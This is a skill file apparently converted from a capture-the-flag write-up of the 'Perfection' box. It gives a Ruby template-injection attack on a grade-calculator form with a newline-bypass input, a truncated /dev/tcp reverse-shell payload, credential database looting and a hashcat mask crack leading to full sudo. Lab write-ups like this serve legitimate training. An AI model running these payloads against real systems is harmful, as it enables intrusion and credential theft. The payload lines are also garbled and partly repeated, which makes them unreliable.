---
id: challenge-perfection-fa0c1f
name: Perfection
description: 结合网站所使用的框架 WEBrick 1.7.0 信息，尝试使用 SSTI 进行注入 SSTI (Server Side Template Injection) - HackTricks 对其进行编码处理 然后发包 即可收到回连的 shell
category: misc
triggers: [perfection, encoding, ctf 11]
tools: [burpsuite, hashcat]
artifacts: [.db]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-2ba866e33622
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Perfection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-2ba866e33622.json` (`TECH-E4155609FC45EBA6`)
**Source validation:** `imported`

## When to use

- Perfection
- encoding
- CTF 11

## Steps

### 1. web 服务

使用 Burp Suite 进行抓包 Documented artifact: POST /weighted-grade-calc HTTP/1.1 Host: {target_ip} Content-Length: 161 Cache-Control: max-age=0 Upgrade-Insecure-Requests: 1 Origin: http://{target_ip} Content-Type: application/x-www-form-urlencoded User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.160 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7 Referer: http://{target_ip}/weighted-grade-calc Accept-Encoding: gzip, deflate, br Accept-Language: zh-CN,zh;q=0.9 Connection: close category1=as&grade1=1&weight1=100&category2=as&grade2=1&weight2=0&category3=as&grade3=1&weight3=0&category4=as&grade4=1&weight4=0&category5=as&grade5=1&weight5=0

### 2. SSTI - Ruby

结合网站所使用的框架 WEBrick 1.7.0 信息，尝试使用 SSTI 进行注入 SSTI (Server Side Template Injection) - HackTricks 对其进行编码处理 然后发包 即可收到回连的 shell Documented artifact: & /dev/tcp/{target_ip}/9999 0>&1'") %>

### 3. SSTI - Ruby (command 2)

结合网站所使用的框架 WEBrick 1.7.0 信息，尝试使用 SSTI 进行注入 SSTI (Server Side Template Injection) - HackTricks 对其进行编码处理 然后发包 即可收到回连的 shell Documented artifact: abc%0a

### 4. SSTI - Ruby (command 3)

结合网站所使用的框架 WEBrick 1.7.0 信息，尝试使用 SSTI 进行注入 SSTI (Server Side Template Injection) - HackTricks 对其进行编码处理 然后发包 即可收到回连的 shell Documented artifact: POST /weighted-grade-calc HTTP/1.1 Host: {target_ip} Content-Length: 281 Cache-Control: max-age=0 Upgrade-Insecure-Requests: 1 Origin: http://{target_ip} Content-Type: application/x-www-form-urlencoded User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.160 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7 Referer: http://{target_ip}/weighted-grade-calc Accept-Encoding: gzip, deflate, br Accept-Language: zh-CN,zh;q=0.9 Connection: close grade1=1&weight1=100&category2=as&grade2=1&weight2=0&category3=as&grade3=1&weight3=0&category4=as&grade4=1&weight4=0&category5=as&grade5=1&weight5=0&category1=abc%0a

### 5. 环境探测

在其中发现有 .sqlite_history 文件 同时，找到 ./Migration/pupilpath_credentials.db 文件，下载到本地进行数据库读取 在数据库中，有 user 表 暂时无法确定哈希的格式 同时，找到一封邮件 /var/spool/mail/susan

**Expected:** (remote) susan@perfection:/home/susan$ ls -lah total 48K drwxr-x--- 7 susan susan 4.0K Feb 26 09:41 . drwxr-xr-x 3 root root 4.0K Oct 27 10:36 .. lrwxrwxrwx 1 root root 9 Feb 28 2023 .bash_history -> /dev/null -rw-r--r-- 1 susan susan 220 Feb 27 2023 .bash_logout -rw-r--r-- 1 susan susan 3.7K Feb 27 2023 .bashrc drwx------ 2 susan susan 4.0K Oct 27 10:36 .cache drwx------ 3 susan susan 4.0K Oct 27 10:36 .gnupg lrwxrwxrwx 1 root root 9 Feb 28 2023 .lesshst -> /dev/null drwxrwxr-x 3 susan susan 4.

### 6. 密码哈希爆破

得到密码之后，就可以访问 sudo 了

```bash
PS D:\_Tools\hashcat-6.2.6> .\hashcat.exe -m 1400 -a 3 abeb6f8eb5722b8ca3b45f6f72a0cf17c7028d62a15a30199347d9d74f39023f susan_nasus_?d?d?d?d?d?d?d?d?d --show
abeb6f8eb5722b8ca3b45f6f72a0cf17c7028d62a15a30199347d9d74f39023f:susan_nasus_413759210
```

**Expected:** (remote) susan@perfection:/var/spool/mail$ sudo -l [sudo] password for susan: Matching Defaults entries for susan on perfection: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty User susan may run the following commands on perfection: (ALL : ALL) ALL

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
